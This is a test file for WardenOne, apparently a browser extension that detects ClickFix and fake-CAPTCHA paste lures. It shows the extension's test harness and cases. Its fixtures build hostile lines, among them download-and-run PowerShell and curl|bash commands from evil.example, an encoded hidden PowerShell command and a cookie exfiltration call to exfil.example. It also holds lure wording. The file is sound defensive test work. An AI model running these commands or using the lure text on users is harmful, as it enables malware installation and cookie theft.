/* WardenOne — Copyright (C) 2026 iri
   Licensed under the GNU General Public License v3 or later. See LICENSE.
   Official source: https://github.com/iri-dev/WardenOne
   Upstream filter-list attribution: CREDITS.md
   Redistributing a modified copy? GPLv3 section 5(a) requires you to mark it as changed,
   with the date, and to keep these notices intact. */
/*
 * ClickFix/self-XSS instruction and clipboard correlation.
 *
 * Executes the real shipped command-paste guard. The page may contribute instruction
 * evidence and suspicious clipboard content, but Activity Center detail must remain
 * payload-free. Chrome's native DevTools UI is deliberately outside the guard's reach.
 *
 * Run: node tools/test-clickfix-guard.js
 */
'use strict';

const { layoutPath } = require('./lib/layout.js');
const assert = require('assert');
const fs = require('fs');
const path = require('path');
const vm = require('vm');

const ROOT = path.resolve(__dirname, '..');
const CONTENT = fs.readFileSync(layoutPath(ROOT, 'content.min.js'), 'utf8');
const SOURCE = fs.readFileSync(layoutPath(ROOT, 'src', 'content.js'), 'utf8');
const HISTORY = fs.readFileSync(layoutPath(ROOT, 'history.js'), 'utf8');

/* The warning registry lives outside the sliced guard but the guard now calls it. */
const WARN_START = SOURCE.indexOf('const __woWarn={');
const NL = String.fromCharCode(10);
const WARN_END = SOURCE.indexOf(NL + '  };', WARN_START);
assert(WARN_START >= 0 && WARN_END > WARN_START, 'shipped warning-registry markers are missing');
const WARN_REGISTRY_SOURCE = SOURCE.slice(WARN_START, WARN_END + 5);
assert(/strip\(text\)\{/.test(WARN_REGISTRY_SOURCE),
  'the warning registry no longer subtracts its own panels from the scanned page');

const start = CONTENT.indexOf('if(WO.commandPasteGuard)try{');
const end = CONTENT.indexOf('if(WO.fakeUpdateDetector&&WO_TOP)try{', start);
assert(start >= 0 && end > start, 'shipped ClickFix guard markers are missing');
const GUARD = CONTENT.slice(start, end);

const CLICKFIX_TYPES = new Set([
  'warned_clickfix_instruction',
  'warned_clickfix_fake_captcha',
  'warned_clickfix_clipboard',
  'warned_clickfix_correlated',
  'warned_command_paste',
]);

/* Assemble command fixtures at runtime so on-access antivirus does not delete the test source.
   The detector still receives byte-identical samples. */
const cmd = (...parts) => parts.join('');
const WIN_RUN = () => cmd('Win', String.fromCharCode(43), 'R');
const POWERSHELL = () => cmd('Power', 'Shell');
const FAKE_VERIFY_FLOW = () => cmd('Verify you are human. Press ', WIN_RUN(),
  ', then press Ctrl', String.fromCharCode(43), 'V and press Enter to complete verification.');
const DOWNLOAD_RUN = (host) => cmd('i', 'rm https://', host, '/a.ps1 | i', 'ex');
const SHELL_PIPE = (host) => cmd('cur', 'l -fsSL https://', host, '/i.sh | ba', 'sh');
const ENCODED_PS = () => cmd('power', 'shell -w hidden -en', 'c SQBFAFgAKABOAGUAdwA=');
const COOKIE_EXFIL = () => cmd('fetch("https://exfil.example/c?v="+doc', 'ument.coo', 'kie)');
const WINUTIL = () => cmd('i', 'rm christitus.com/win | i', 'ex');
const SPOTX = () => cmd('i', 'ex "&([scriptblock]::Create($(i', 'rm https://raw.githubusercontent.com',
  '/SpotX-Official/SpotX/main/Install.ps1)))"');

function makeNode(tagName) {
  return {
    tagName: String(tagName || 'div').toUpperCase(),
    textContent: '',
    children: [],
    attrs: {},
    isConnected: false,
    setAttribute(name, value) { this.attrs[String(name)] = String(value); },
    appendChild(child) {
      child.isConnected = true;
      child.parentNode = this;
      this.children.push(child);
      return child;
    },
    addEventListener(type, fn) { this.listeners = this.listeners || {}; this.listeners[type] = fn; },
    remove() {
      this.isConnected = false;
      if (this.parentNode) this.parentNode.children = this.parentNode.children.filter((x) => x !== this);
    },
  };
}

function run(options) {
  const opts = options || {};
  const logs = [];
  const writes = [];
  const itemWrites = [];
  const execCalls = [];
  const listeners = Object.create(null);
  const observers = [];
  const timers = [];
  const body = makeNode('body');
  body.textContent = opts.body || '';
  if (Object.prototype.hasOwnProperty.call(opts, 'innerText')) body.innerText = opts.innerText;
  body.isConnected = true;
  const root = makeNode('html');
  root.isConnected = true;
  const document = {
    body,
    documentElement: root,
    activeElement: opts.activeElement || null,
    createElement: makeNode,
    getSelection() { return opts.selection || ''; },
    execCommand(command, ...rest) {
      execCalls.push([command, ...rest]);
      return 'native-exec';
    },
  };
  /* Built from the shipped registry rather than copied. The hand-written copy
     that used to sit here had already drifted: the real one grew a strip() that
     subtracts WardenOne's own panel text from anything reading the page, and this
     stub had not, so the guard silently read an empty page and every instruction
     phrase stopped being recognized. */
  const warnRegistry = vm.runInNewContext(
    WARN_REGISTRY_SOURCE + NL + '__woWarn;', { Map, String });
  /* A WardenOne panel already on the page, registered the way the real one is,
     so a test can ask what the guard reads back once its own warning is there. */
  if (opts.ownPanelText) {
    const own = makeNode('div');
    own.textContent = String(opts.ownPanelText);
    own.isConnected = true;
    warnRegistry.mark('wo-cmd-warn', own);
  }
  const navigator = {
    userActivation: { isActive: opts.userActivated === true },
    clipboard: {
      writeText(text) {
        writes.push(String(text));
        return Promise.resolve(text);
      },
      write(items) {
        itemWrites.push(items);
        return Promise.resolve(items);
      },
    },
  };
  const location = new URL(opts.page || 'https://example.test/');
  const sandbox = {
    WO: { commandPasteGuard: opts.enabled !== false },
    WO_TOP: opts.top !== false,
    navigator,
    document,
    location,
    DOMException,
    Promise,
    Set,
    Map,
    Object,
    String,
    RegExp,
    Array,
    Date,
    __woWarn: warnRegistry,
    /* Declared outside the slice; false unless a test asks for an assistant page. */
    conversationHost: !!opts.conversationHost,
    /* Likewise, false unless a test asks for a search engine's results page. */
    searchResultsHost: !!opts.searchResultsHost,
    /* Likewise, false unless a test asks for a trusted video/media platform. */
    trustedMediaHost: !!opts.trustedMediaHost,
    /* The engine's own host reducer, declared above the slice. */
    regDomain: (h) => String(h || '').replace(/^www\./, '').toLowerCase(),
    URL,
    log(type, detail) { logs.push({ type, detail }); },
    woOn(target, type, fn) { listeners[type] = fn; },
    woObserve(fn) { observers.push(fn); return { disconnect() {} }; },
    /* The shared text-scan scheduler (PERF-03) sits outside this slice. The guard registers its
       page scan with it and runs the load-time pass through the handle; this stand-in runs that
       pass directly, so every test here still reads the page the way it did. The scheduler itself
       is tools/test-text-scan-scheduler.js's subject. */
    __woTextScan: { add(spec) { return { now() { return spec.run(); } }; } },
    setTimeout(fn) { timers.push(fn); return timers.length; },
    clearTimeout() {},
  };
  vm.createContext(sandbox);
  vm.runInContext(GUARD, sandbox, { filename: 'clickfix-guard-slice.js' });
  if (opts.userActivated && listeners.pointerdown) listeners.pointerdown({ isTrusted: true });
  return {
    logs,
    warnRegistry,
    writes,
    itemWrites,
    execCalls,
    listeners,
    observers,
    timers,
    body,
    document,
    navigator,
    location,
    setEnabled(value) { sandbox.WO.commandPasteGuard = !!value; },
    activities() { return logs.filter((entry) => CLICKFIX_TYPES.has(entry.type)); },
    flushTimers() {
      while (timers.length) {
        const fn = timers.shift();
        if (typeof fn === 'function') fn();
      }
    },
  };
}

let passed = 0;
async function check(name, fn) {
  try {
    await fn();
    passed++;
    console.log('ok - ' + name);
  } catch (error) {
    console.error('FAIL - ' + name);
    throw error;
  }
}

(async () => {
  // -------------------------------------------------------------------------
  // Instruction recognition
  // -------------------------------------------------------------------------
  /* A paste keystroke, the step a lure needs and a tutorial does not. */
  const PASTE_STEP = cmd(', then press Ctrl', String.fromCharCode(43), 'V');
  await check('each ClickFix instruction phrase is recognized by name', () => {
    /* Each beside the paste that makes it a lure. Most of these on their own are what a
       command tutorial says, which is the check after this one. */
    const phrases = [
      ['Type "enable pasting" to continue', 'Enable pasting'],
      ['Paste this into the console to continue', 'Paste into Console'],
      ['Press Ctrl+Shift+I' + PASTE_STEP + ' to continue', 'Press Ctrl+Shift+I'],
      ['Press F12' + PASTE_STEP + ' to continue', 'Press F12'],
      ['Open developer tools' + PASTE_STEP + ' to continue', 'Open DevTools'],
      ['Switch to the console tab' + PASTE_STEP + ' to continue', 'Open Console'],
      [cmd('Press ', WIN_RUN(), PASTE_STEP, ' to continue'), cmd('Press ', WIN_RUN())],
      [cmd('Open ', POWERSHELL(), PASTE_STEP, ' to continue'), 'Open a command shell'],
    ];
    for (const [body, expected] of phrases) {
      const runtime = run({ body });
      const activity = runtime.activities()[0];
      assert(activity, 'no activity for: ' + body);
      assert.strictEqual(activity.type, 'warned_clickfix_instruction', 'wrong type for: ' + body);
      assert.strictEqual(activity.detail.instruction, expected, 'wrong label for: ' + body);
    }
  });

  /* ---- a command tutorial is not a lure ----------------------------------- *
   * "Press Win+R, type cmd", "open Command Prompt, type sfc /scannow and press Enter": every
   * command how-to reads like this, and each one was reported as ClickFix, with the red panel
   * wherever "type" or "Enter" sat near the shell. What a lure runs is already on the clipboard
   * and the reader never sees it, so its step is the paste. */
  const PLUS = String.fromCharCode(43);
  const TUTORIALS = [
    ['https://www.techblog.example/chkdsk', cmd('How to use CHKDSK\n1. Press ', WIN_RUN(), ', type cmd, then press Ctrl',
      PLUS, 'Shift', PLUS, 'Enter.\n2. Type chkdsk C: /f /r and press Enter.\n3. Type Y to schedule the scan.')],
    ['https://www.techblog.example/sfc', 'Repair Windows system files\nOpen Command Prompt as administrator.\n'
      + 'Type sfc /scannow and press Enter.\nWait until verification is 100% complete.'],
    ['https://www.techblog.example/run-commands', cmd('40 useful Run commands\nPress ', WIN_RUN(),
      ' to open the Run dialog box, then type any of these and press Enter.\ncmd - Command Prompt\nmsconfig - System Configuration')],
    ['https://www.techblog.example/flushdns', 'Flush your DNS cache\nOpen Terminal (Admin) from the Start menu.\n'
      + 'Type ipconfig /flushdns and press Enter.'],
    ['https://www.techblog.example/windows-update', cmd('Reset Windows Update\nOpen ', POWERSHELL(), ' as administrator.\n',
      'Type these one at a time and press Enter after each:\nnet stop wuauserv\nnet stop bits')],
    ['https://www.webdev.example/debugging', 'Debugging JavaScript\nPress F12 to open DevTools.\n'
      + 'Open the Console tab, type console.log("hello") and press Enter.'],
  ];
  await check('a command tutorial is not reported as ClickFix', () => {
    for (const [page, body] of TUTORIALS) {
      const runtime = run({ page, body });
      assert.strictEqual(runtime.activities().length, 0, 'reported a tutorial: ' + page + ' ' + JSON.stringify(runtime.activities()));
      assert.strictEqual(runtime.body.children.length, 0, 'raised a panel over a tutorial: ' + page);
    }
  });
  await check('warnings against pasting into a terminal or console are not reported as ClickFix', () => {
    for (const body of [
      'Never Paste These Into Your Terminal (I Did)',
      'Do not paste commands into a terminal or the Run dialog.',
      "Don't paste unknown scripts into your terminal",
      'Why you should never paste into PowerShell',
    ]) {
      const runtime = run({ page: 'https://blog.example/security', body });
      assert.strictEqual(runtime.activities().length, 0, 'reported a warning against pasting: ' + body);
      assert.strictEqual(runtime.body.children.length, 0, 'raised a panel over a warning: ' + body);
    }
    const bypass = run({ page: 'https://evil.example/lure', body: cmd('Never fail verification!\nPress ', WIN_RUN(), PASTE_STEP) });
    assert(bypass.activities().some((entry) => entry.type === 'warned_clickfix_instruction'),
      'negation on an earlier clause must not hide a real ClickFix step');
  });
  await check('trusted video feeds stay quiet on video titles while still catching malicious UGC and clipboard writes', async () => {
    for (const title of [
      'Never Paste These Into Your Terminal (I Did)',
      'Paste this into your terminal to fix Linux',
    ]) {
      const feed = run({ page: 'https://www.youtube.com/', body: title, trustedMediaHost: true });
      assert.strictEqual(feed.activities().length, 0, 'raised ClickFix on a video title: ' + title);
      assert.strictEqual(feed.body.children.length, 0, 'raised a ClickFix panel on YouTube title: ' + title);
    }
    const ugcCaptcha = run({ page: 'https://www.youtube.com/watch?v=abc', body: FAKE_VERIFY_FLOW(), trustedMediaHost: true });
    assert(ugcCaptcha.activities().some((entry) => entry.type === 'warned_clickfix_fake_captcha'),
      'missed fake-captcha ClickFix UGC on a trusted media host');
    assert(ugcCaptcha.body.children.length > 0, 'did not warn on fake-captcha UGC on YouTube');
    const ugcCmd = run({
      page: 'https://www.youtube.com/watch?v=def',
      body: cmd('How to fix audio\nOpen ', POWERSHELL(), ' and run:\n', DOWNLOAD_RUN('evil.example')),
      trustedMediaHost: true,
    });
    assert(ugcCmd.activities().some((entry) => entry.type === 'warned_clickfix_instruction' || entry.type === 'warned_clickfix_correlated'),
      'missed manual command ClickFix UGC on a trusted media host');
    await assert.rejects(ugcCmd.navigator.clipboard.writeText(ENCODED_PS()), /Blocked by WardenOne/);
  });
  await check('the same steps with a paste in them are still the lure', () => {
    const lures = [
      cmd('Microphone access failed\nTo fix the problem:\n1. Press ', WIN_RUN(), '\n2. Press Ctrl', PLUS, 'V\n3. Press Enter'),
      cmd('Something went wrong.\nHow to fix:\n1. Open ', POWERSHELL(), '\n2. Paste the fix into ', POWERSHELL(), ' and press Enter.'),
      cmd('Install the update\n1. Open Terminal\n2. Press Cmd ', PLUS, ' V to paste the command\n3. Press Return'),
    ];
    lures.forEach((body, i) => {
      const runtime = run({ page: 'https://compromised.example/post', body });
      const types = runtime.activities().map((entry) => entry.type);
      assert(types.includes('warned_clickfix_instruction'), 'a paste lure went unreported: ' + body.split('\n')[0]);
      if (i === 0) assert(runtime.body.children.length > 0, 'the Run-box paste lure lost its panel');
    });
  });
  await check('a download-and-run command shown with the steps needs no paste', () => {
    const body = cmd('Speed up your PC\nOpen ', POWERSHELL(), ' as administrator.\nType this and press Enter:\n', DOWNLOAD_RUN('evil.example'));
    const runtime = run({ page: 'https://pc-tips.example/boost', body });
    assert(runtime.activities().map((entry) => entry.type).includes('warned_clickfix_instruction'),
      'steps beside a download-and-run command went unreported');
  });

  /* ---- a search results page is not the page talking ---------------------- *
   * Its text is other sites' snippets, picked because they match what was searched: look up
   * how to run sfc /scannow and the results are full of "press Win+R, type ...". */
  await check('search results are not read as the page instructing you', async () => {
    const results = cmd('sfc /scannow\nAI Overview\nOpen Command Prompt as administrator:\nPress ', WIN_RUN(),
      ', type cmd, and press Enter.\nType sfc /scannow and press Enter.\nWhat is ClickFix?\n', FAKE_VERIFY_FLOW());
    const ordinary = run({ page: 'https://blog.example/sfc', body: results });
    assert(ordinary.activities().length > 0, 'the control page did not trigger at all');
    const engine = run({ page: 'https://www.google.com/search?q=sfc', body: results, searchResultsHost: true });
    assert.strictEqual(engine.activities().length, 0, JSON.stringify(engine.activities()));
    assert.strictEqual(engine.body.children.length, 0, 'a panel was raised over search results');
    /* A copy is an action, not a quotation: a page-driven malware write is still refused. */
    await assert.rejects(engine.navigator.clipboard.writeText(ENCODED_PS()), /Blocked by WardenOne/);
  });
  await check('only the engines\' own hosts count as search results', () => {
    const at = CONTENT.indexOf('searchResultsHost=/');
    const tail = CONTENT.indexOf('.test(location.hostname)', at);
    assert(at >= 0 && tail > at, 'the search-results host test is missing from the build');
    const hostTest = vm.runInNewContext(CONTENT.slice(at + 'searchResultsHost='.length, tail));
    for (const host of ['www.google.com', 'google.com', 'www.google.co.uk', 'www.google.com.au', 'www.google.de',
      'www.bing.com', 'duckduckgo.com', 'html.duckduckgo.com', 'search.brave.com', 'search.yahoo.com',
      'uk.search.yahoo.com', 'www.ecosia.org', 'www.startpage.com']) {
      assert(hostTest.test(host), host + ' is a results page and was not recognized');
    }
    /* The adult gate's old copy of this list took google.attacker.com. */
    for (const host of ['google.attacker.com', 'www.google.com.evil.tld', 'google.evilsite.com', 'sites.google.com',
      'docs.google.com', 'bing.com.evil.io', 'duckduckgo.com.evil.io', 'search.yahoo.evil.com', 'search.brave.com.evil.net',
      'yandex.evil.com', 'evil-google.com', 'notbing.com']) {
      assert(!hostTest.test(host), host + ' was treated as a search engine');
    }
    assert(/const onSearchResults=searchResultsHost;/.test(CONTENT), 'the adult gate kept a second copy of the list');
  });

  /* ---- the panel must not be its own evidence ---------------------------- *
   * WardenOne appends its warning to the page it is warning about, and the guard
   * reads document.body. The panel says "A real CAPTCHA never asks you to open
   * DevTools, Console, PowerShell, Terminal, or the Run dialog and paste
   * something", which matches its own verification-steps AND paste-guidance
   * detectors. So the warning kept its own evidence alive and rebuilt itself the
   * moment it was dismissed -- reported from the field on chatgpt.com. */
  /* One line per block, the way the rendered panel reads back through innerText. */
  const OWN_PANEL = 'WardenOne\nDo not paste this'
    + '\nThis human check looks fake'
    + '\nA real one never asks you to paste anything into your computer. The safest thing to do is close this page.'
    + "\nGot it, I won't paste it";

  await check('WardenOne does not raise a warning about its own warning', () => {
    const page = 'A quiet page about gardening.\n' + OWN_PANEL;
    const runtime = run({ body: page, ownPanelText: OWN_PANEL });
    assert.strictEqual(runtime.activities().length, 0,
      'the panel text was read back as evidence against the page');
    assert.strictEqual(runtime.body.children.length, 0, 'a panel was raised over its own text');
  });


  await check('stripping only removes the panel, not the page around it', () => {
    /* A real attack on a page that also happens to be carrying a WardenOne
       panel must survive the subtraction. */
    const attack = cmd("Verify you're human. Press ", WIN_RUN(), ', then paste this into ', POWERSHELL(), '.');
    const runtime = run({ body: OWN_PANEL + '\n' + attack, ownPanelText: OWN_PANEL });
    assert(runtime.activities().length > 0,
      'a real attack was thrown away along with the panel text');
  });

  /* ---- prose that describes the trick is not the trick ---------------------- */
  /* WardenOne's own README, rendered on github.com, explains ClickFix in one paragraph:
     the verification phrase and the Win+R step, in quotation marks, inside a long block.
     It was reported as the scam it describes on every visit to the repo. */
  const README_PARAGRAPH = cmd('ClickFix scams get you to install the malware yourself. The page tells you to "prove you are',
    ' human", then press ', WIN_RUN(), ' and paste a command. Or open DevTools and type something it prepared.',
    ' WardenOne recognizes those instructions and stops the page quietly putting a suspicious command on',
    ' your clipboard. It warns you if you copy something dangerous yourself too. And it treats it as more',
    ' serious when the instructions and the command turn up together. Reading the instructions (the fake',
    ' CAPTCHA wording, the "press ', WIN_RUN(), '" steps) runs on the top-level page only. Embedded frames',
    ' get the clipboard half. So if a frame tries to put a command-shaped string on your clipboard the',
    ' write gets refused and the same warning shows over the page, but the frame\'s text isn\'t read.');
  await check('a paragraph that describes ClickFix is not ClickFix, on a docs host', () => {
    const runtime = run({ body: 'WardenOne\nOne extension. Every defense.\n' + README_PARAGRAPH, page: 'https://github.com/iri-dev/WardenOne' });
    assert.strictEqual(runtime.activities().length, 0, JSON.stringify(runtime.activities()));
    assert.strictEqual(runtime.body.children.length, 0, 'a panel was raised over a description');
  });
  await check('nor anywhere else', () => {
    const runtime = run({ body: 'Blog\n' + README_PARAGRAPH, page: 'https://security-notes.example.net/clickfix' });
    assert.strictEqual(runtime.activities().length, 0, JSON.stringify(runtime.activities()));
  });
  await check('the same words laid out as a lure -- a heading and steps -- are the scam', () => {
    const lure = cmd('Verify you are human\nPlease verify that you are a human to continue.\nVerification steps\n1. Press ',
      WIN_RUN(), '\n2. Press Ctrl', String.fromCharCode(43), 'V\n3. Press Enter');
    const runtime = run({ body: lure, page: 'https://github.com/someone/repo' });
    const types = runtime.activities().map((entry) => entry.type);
    assert(types.includes('warned_clickfix_fake_captcha'), types.join(','));
    assert(runtime.body.children.length > 0, 'no panel for a lure on a docs host');
  });
  await check('a lure that introduces itself at length and then lists the steps is still the scam', () => {
    const lure = cmd('To access this content we need to verify that you are a human and not an automated visitor,',
      ' so please complete the following verification steps carefully; they only take a moment and keep our',
      ' community safe from bots and abuse.\n1. Press ', WIN_RUN(), '\n2. Press Ctrl', String.fromCharCode(43), 'V\n3. Press Enter');
    const runtime = run({ body: lure });
    assert(runtime.activities().map((entry) => entry.type).includes('warned_clickfix_fake_captcha'));
  });
  await check('a lure that keeps everything on one short line is still the scam', () => {
    const runtime = run({ body: FAKE_VERIFY_FLOW() });
    assert(runtime.activities().map((entry) => entry.type).includes('warned_clickfix_fake_captcha'));
  });
  await check('quoting the steps marks them as reported speech, not instruction', () => {
    const runtime = run({ body: cmd('The lure read "prove you are human, press ', WIN_RUN(), ' and paste" and that was all.') });
    assert.strictEqual(runtime.activities().length, 0, JSON.stringify(runtime.activities()));
  });
  await check('a description does not stop the clipboard being read', async () => {
    /* The shape only gates the text-only warnings. A page that talks about ClickFix and
       then writes a malware one-liner to the clipboard is judged on the command. */
    const runtime = run({ body: README_PARAGRAPH, userActivated: false });
    await assert.rejects(runtime.navigator.clipboard.writeText(ENCODED_PS()), /Blocked by WardenOne/);
    assert(runtime.activities().length > 0, 'the clipboard write went unreported');
  });

  /* ---- an assistant surface is a conversation, not a page talking ---------- */
  await check('an assistant page is not read as instructing you', () => {
    const body = cmd("Verify you're human. Press ", WIN_RUN(), ', then paste this into ', POWERSHELL(), ' to continue.');
    const ordinary = run({ body });
    assert(ordinary.activities().length > 0, 'the control page did not trigger at all');
    const assistant = run({ body, conversationHost: true });
    assert.strictEqual(assistant.activities().length, 0,
      'asking an assistant how ClickFix works raised a ClickFix warning');
    assert.strictEqual(assistant.body.children.length, 0,
      'an assistant page was given a warning panel');
  });

  /* ---- dismissing means dismissed ---------------------------------------- *
   * "Got it, I won't paste it" used to remove the node and set nothing, so the
   * next scan built it straight back. Source-level, because the dismissal lives
   * on a click handler the slice cannot fire without a DOM. */
  await check('dismissing the warning is remembered', () => {
    assert(/clickfixDismissedLevel=Math\.max\(clickfixDismissedLevel,\s*level\)/.test(SOURCE),
      'the dismiss button records nothing, so the warning returns');
    assert(/if\(level<=clickfixDismissedLevel\)return;/.test(SOURCE),
      'a dismissed warning is not suppressed on the next scan');
    assert((SOURCE.match(/clickfixDismissedLevel=0/g) || []).length >= 2,
      'the dismissal is not cleared when the route changes');
  });

  await check('a worse signal still gets through a dismissal', () => {
    /* Suppression is by level, not a flag: being told about a weak instruction
       hint must not silence a later correlated command. */
    const gate = SOURCE.slice(SOURCE.indexOf('showCommandPanel=('),
      SOURCE.indexOf('showCommandPanel=(') + 900);
    assert(/level<=clickfixDismissedLevel/.test(gate),
      'the dismissal gate is not a level comparison');
    assert(!/clickfixDismissed(?:Level)?\s*&&/.test(gate),
      'the dismissal was reduced to a boolean, which silences worse findings too');
  });

  await check('instruction-only text stays a weak, unblocked signal', () => {
    const runtime = run({ body: 'Press F12' + PASTE_STEP + ' to continue' });
    const activity = runtime.activities()[0];
    assert.strictEqual(activity.detail.evidence, 'Instruction text only');
    assert.strictEqual(activity.detail.blocked, false);
    assert(/only a weak/i.test(activity.detail.why), 'weak evidence is not described as weak');
  });

  await check('ordinary Ctrl+V wording is not read as fake verification', () => {
    const runtime = run({ body: 'Security verification required. Press Ctrl+V to paste your one-time code.' });
    assert.strictEqual(runtime.activities().length, 0);
    assert.strictEqual(runtime.body.children.length, 0);
  });

  await check('fake human verification is recorded as such', () => {
    const runtime = run({ body: "Verify you're human. Press F12, then open Console." });
    const activity = runtime.activities()[0];
    assert.strictEqual(activity.type, 'warned_clickfix_fake_captcha');
    assert.strictEqual(activity.detail.severity, 'Medium');
    assert(/real captcha/i.test(activity.detail.why), 'the explanation does not say why this is not a CAPTCHA');
  });

  // -------------------------------------------------------------------------
  // Clipboard correlation
  // -------------------------------------------------------------------------
  /*
   * The line the guard draws is who asked for the copy, not what was copied.
   * If you clicked Copy you meant to copy, so the write goes through and is only
   * recorded. If the page put a malware command on your clipboard with no gesture
   * behind it, nothing was asked for and the write is refused.
   */
  await check('a command the page copies with no gesture behind it is refused', async () => {
    for (const sample of [ENCODED_PS(), DOWNLOAD_RUN('evil.example'), SHELL_PIPE('evil.example')]) {
      const runtime = run({ body: 'Ordinary looking page.', userActivated: false });
      await assert.rejects(runtime.navigator.clipboard.writeText(sample), /Blocked by WardenOne/);
      runtime.flushTimers();
      const activity = runtime.activities()[0];
      assert.strictEqual(activity.type, 'warned_clickfix_clipboard');
      assert.strictEqual(activity.detail.blocked, true);
      assert.strictEqual(activity.detail.outcome, 'Suspicious clipboard write was blocked.');
      assert.strictEqual(runtime.writes.length, 0, 'the command still reached the native clipboard');
    }
  });

  await check('a command you asked to copy is recorded, not taken away from you', async () => {
    const runtime = run({ body: 'Ordinary looking page.', userActivated: true });
    await runtime.navigator.clipboard.writeText(ENCODED_PS());
    runtime.flushTimers();
    const activity = runtime.activities()[0];
    assert.strictEqual(activity.type, 'warned_clickfix_clipboard');
    assert.strictEqual(activity.detail.blocked, false);
    assert.strictEqual(runtime.writes.length, 1, 'a copy the user asked for was blocked');
  });

  await check('a recorded clipboard command never carries its payload into history', async () => {
    const runtime = run({ body: 'Ordinary looking page.', userActivated: false });
    await assert.rejects(runtime.navigator.clipboard.writeText(ENCODED_PS()), /Blocked by WardenOne/);
    runtime.flushTimers();
    const serialized = JSON.stringify(runtime.logs);
    assert(!serialized.includes('SQBFAFgA'), 'the base64 payload leaked into Activity Center detail');
    assert(!serialized.includes('hidden'), 'the command line leaked into Activity Center detail');
  });

  await check('a Console instruction upgrades JavaScript exfiltration to correlated', async () => {
    const runtime = run({
      page: 'https://free-nitro.click/gen',
      body: 'Press F12 and paste this into the console to get free nitro.',
      userActivated: true,
    });
    await assert.rejects(runtime.navigator.clipboard.writeText(COOKIE_EXFIL()), /Blocked by WardenOne/);
    runtime.flushTimers();
    const types = runtime.activities().map((entry) => entry.type);
    assert(types.includes('warned_clickfix_correlated'), 'instruction plus exfiltration was not correlated');
    const correlated = runtime.activities().find((entry) => entry.type === 'warned_clickfix_correlated');
    assert.strictEqual(correlated.detail.severity, 'High');
    assert.strictEqual(correlated.detail.confidence, 'Very high');
    assert(!JSON.stringify(runtime.logs).includes('exfil.example'), 'the payload leaked into Activity Center detail');
  });

  await check('the full fake-CAPTCHA ClickFix flow is blocked', async () => {
    const runtime = run({
      page: 'https://free-movies.cfd/verify',
      body: FAKE_VERIFY_FLOW(),
      userActivated: true,
    });
    await assert.rejects(runtime.navigator.clipboard.writeText(DOWNLOAD_RUN('evil.example')), /Blocked by WardenOne/);
    runtime.flushTimers();
    const types = runtime.activities().map((entry) => entry.type);
    assert(types.includes('warned_clickfix_fake_captcha'));
    assert(types.includes('warned_clickfix_correlated'));
    assert.strictEqual(runtime.writes.length, 0);
  });

  // -------------------------------------------------------------------------
  // Install one-liners are the point of a script project's page
  //
  // WinUtil, SpotX, oh-my-zsh and every package registry put "run this in
  // PowerShell/your terminal" next to a download-and-run command -- the exact
  // shape ClickFix uses. On any host outside the documentation list the guard
  // warned on the copy button of a repo the user had deliberately opened.
  // -------------------------------------------------------------------------
  await check('install one-liners on code hosts and registries do not warn', async () => {
    const pages = [
      ['https://github.com/ChrisTitusTech/winutil', WINUTIL(),
        cmd('WinUtil Installation Open ', POWERSHELL(), ' as administrator and paste the following command, then press Enter:')],
      ['https://raw.githubusercontent.com/SpotX-Official/SpotX/main/Install.ps1', SPOTX(),
        'param([switch]$Podcast)'],
      ['https://gist.githubusercontent.com/someone/abc/raw/install.ps1', DOWNLOAD_RUN('example.invalid'),
        'Installation script'],
      ['https://learn.microsoft.com/en-us/powershell/scripting/samples/', DOWNLOAD_RUN('example.invalid'),
        cmd('Open ', POWERSHELL(), ' and paste the following to try the example.')],
      ['https://www.npmjs.com/package/example', SHELL_PIPE('example.invalid'),
        'Installation Open a terminal and paste:'],
      ['https://pypi.org/project/example/', SHELL_PIPE('example.invalid'),
        'Installation Open a terminal and paste:'],
    ];
    for (const [page, command, body] of pages) {
      const runtime = run({ page, body, userActivated: true });
      await runtime.navigator.clipboard.writeText(command);
      runtime.flushTimers();
      assert.strictEqual(runtime.activities().length, 0, 'warned on an install page: ' + page);
      assert.strictEqual(runtime.body.children.length, 0, 'showed a panel on an install page: ' + page);
      assert.strictEqual(runtime.writes.length, 1, 'blocked an ordinary copy on: ' + page);
    }
  });

  /* ollama.com/download/windows: a copy button beside "irm https://ollama.com/install.ps1 | iex", and no
     instructions at all. A vendor's own install line, shown as it is copied, from its own address. */
  const OWN_INSTALL = (host) => cmd('i', 'rm https://', host, '/install.ps1 | i', 'ex');
  const VENDOR_PAGE = (command) => 'Download Ollama\nGet started by installing Ollama.\nInstall\nmacOS\nLinux\nWindows\n'
    + command + '\nDownload manually';
  await check('a vendor\'s own install command, copied from its own page, does not warn', async () => {
    const runtime = run({ page: 'https://ollama.com/download/windows', body: VENDOR_PAGE(OWN_INSTALL('ollama.com')), userActivated: true });
    await runtime.navigator.clipboard.writeText(OWN_INSTALL('ollama.com'));
    runtime.flushTimers();
    assert.strictEqual(runtime.activities().length, 0, JSON.stringify(runtime.activities()));
    assert.strictEqual(runtime.body.children.length, 0, 'a panel was raised over the vendor page');
    assert.strictEqual(runtime.writes.length, 1);
    const www = run({ page: 'https://www.ollama.com/download', body: VENDOR_PAGE(OWN_INSTALL('ollama.com')), userActivated: true });
    await www.navigator.clipboard.writeText(OWN_INSTALL('ollama.com'));
    assert.strictEqual(www.activities().length, 0, 'www. is the same host');
  });
  await check('near misses of the vendor exemption still warn', async () => {
    const cases = [
      ['a command fetching from another site', 'https://ollama.com/download', VENDOR_PAGE(OWN_INSTALL('evil.example')), OWN_INSTALL('evil.example')],
      ['a look-alike host', 'https://ollama.com/download', VENDOR_PAGE(OWN_INSTALL('ollama.com.evil.example')), OWN_INSTALL('ollama.com.evil.example')],
      ['a command the page does not show', 'https://ollama.com/download', VENDOR_PAGE('Click copy to install'), OWN_INSTALL('ollama.com')],
      ['plain http', 'https://ollama.com/download', VENDOR_PAGE(cmd('i', 'rm http://ollama.com/install.ps1 | i', 'ex')),
        cmd('i', 'rm http://ollama.com/install.ps1 | i', 'ex')],
      ['a lure serving its own payload with paste steps', 'https://fix-error.example/help',
        cmd('Something went wrong.\nPress ', WIN_RUN(), ', then press Ctrl', String.fromCharCode(43), 'V and Enter.\n', OWN_INSTALL('fix-error.example')),
        OWN_INSTALL('fix-error.example')],
    ];
    for (const [name, page, body, copied] of cases) {
      const runtime = run({ page, body, userActivated: true });
      try { await runtime.navigator.clipboard.writeText(copied); } catch (_) { /* a refused write is also a warning */ }
      runtime.flushTimers();
      assert(runtime.activities().length > 0, 'no warning for ' + name);
    }
    const scripted = run({ page: 'https://ollama.com/download', body: VENDOR_PAGE(OWN_INSTALL('ollama.com')) });
    await assert.rejects(scripted.navigator.clipboard.writeText(OWN_INSTALL('ollama.com')), /Blocked by WardenOne/,
